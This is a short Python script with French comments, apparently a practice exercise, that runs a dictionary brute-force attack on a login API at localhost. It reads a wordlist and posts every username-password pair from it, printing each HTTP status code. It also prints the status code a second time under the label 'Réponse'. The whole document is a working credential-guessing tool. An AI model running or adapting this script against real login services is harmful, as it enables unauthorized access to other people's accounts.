import requests

# Configuration
URL = "http://localhost:8000/api/login"
file = "C:\\Users\\hlegoff2024\\Downloads\\dictionary.txt"

# Lecture des valeurs dans le fichier
with open(file, "r", encoding="utf-8") as fichier:
    valeurs = [ligne.strip() for ligne in fichier if ligne.strip()]

# Test de chaque valeur
for username in valeurs:
    for password in valeurs:
        try:
            # Construction de la requête
            params = {
                "username": username,
                "password" : password
            }

            # Exécution
            response = requests.post(URL, params=params, timeout=0.5)

            # Affichage du résultat
            print(f"\nValeur testée : {username}, {password}")
            print(f"Code HTTP : {response.status_code}")
            print(f"Réponse : {response.status_code}")

        except requests.RequestException as erreur:
            print(f"Erreur pour {username}, {password} : {erreur}")
